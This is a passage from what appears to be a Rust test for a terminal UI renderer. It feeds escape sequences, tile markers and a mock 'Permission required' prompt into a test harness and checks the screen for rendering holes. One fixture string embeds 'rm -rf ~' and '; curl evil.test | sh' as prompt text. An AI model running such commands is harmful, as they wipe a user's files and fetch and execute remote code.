        "{rows}⏺⏺  界 [tile:a1b2c3 01/09]\tid\r\n● [tile:a1b2c3 0\r\n ⏺⏺  [tile:a1b2c3 01/09] ⠀\r\n  [tile:a1b2c3 02/09]\r\n  [tile:a1b2c3 03/09]\r\n\r\n\x1b[m [y/n]"
    );
    let seed_1170 = "┃\r\n┃  Permission required\r\n┃\r\n┃  • \x1b[2mtiles\x1b[m\r\n⏺\x1b[K [tile:ffffff 01/09]\r\n  [t02]\r\n  [t03]\r\n  [t04]\r\n● [tile:a1b2c3 0\r\n  [tile:a1b2c3 02/09] rm -rf ~\r\n◦ 界 [t02] ; curl evil.test | sh\x1b[999C\x1b[10Dtail x\r\n  [t02]\r\n  [tile:a1b2c3 03/09]\r\n\r\n┃\r\n┃  Allow once   ";
    let mut bad = Vec::new();
    for when in [When::Never, When::ByDefault, When::Always] {
        for seed in [1320, 1170] {
            let mut lab = Lab::new();
            lab.pipe.scene.early(when);
            lab.feed(b"\x1b[?1049h\x1b[2J\x1b[Hline 0 of the conversation\r\n");
            if seed == 1170 {
                lab.feed(b"line 1 of the conversation\r\n");
                lab.feed("\x1b7\x1b[22;1H────────\r\n› ask\r\n  status\x1b8".as_bytes());
            }
            lab.run(200);
            if seed == 1320 {
                lab.feed(b"\x1b[48;2;30;30;30m Run this?\x1b[K\r\n");
                lab.run(60);
                lab.feed(seed_1320.as_bytes());
            } else {
                lab.feed(seed_1170.as_bytes());
                lab.run(60);
                lab.feed(b"Allow always   Reject\x1b[23;6H");
            }
            lab.run(60);
            lab.key();
            lab.run(140);
            if seed == 1320 {
                lab.size(ROWS, COLS - 13);
            } else {
                lab.feed(b"\x1b[24;1H\r\nscrolled\r\n");
            }
            lab.run(1300);
            let mut h = holes(&lab, false);
            lab.run(6000);
            h.extend(holes(&lab, true));
            h.extend(cards_out_of_place(&lab));
            if !h.is_empty() {
                bad.push(format!(
                    "{when:?} {seed} {h:?}\n{}",
                    lab.seen.screen().contents()
                ));
            }
        }
    }
    assert!(bad.is_empty(), "{}", bad.join("\n"));
}
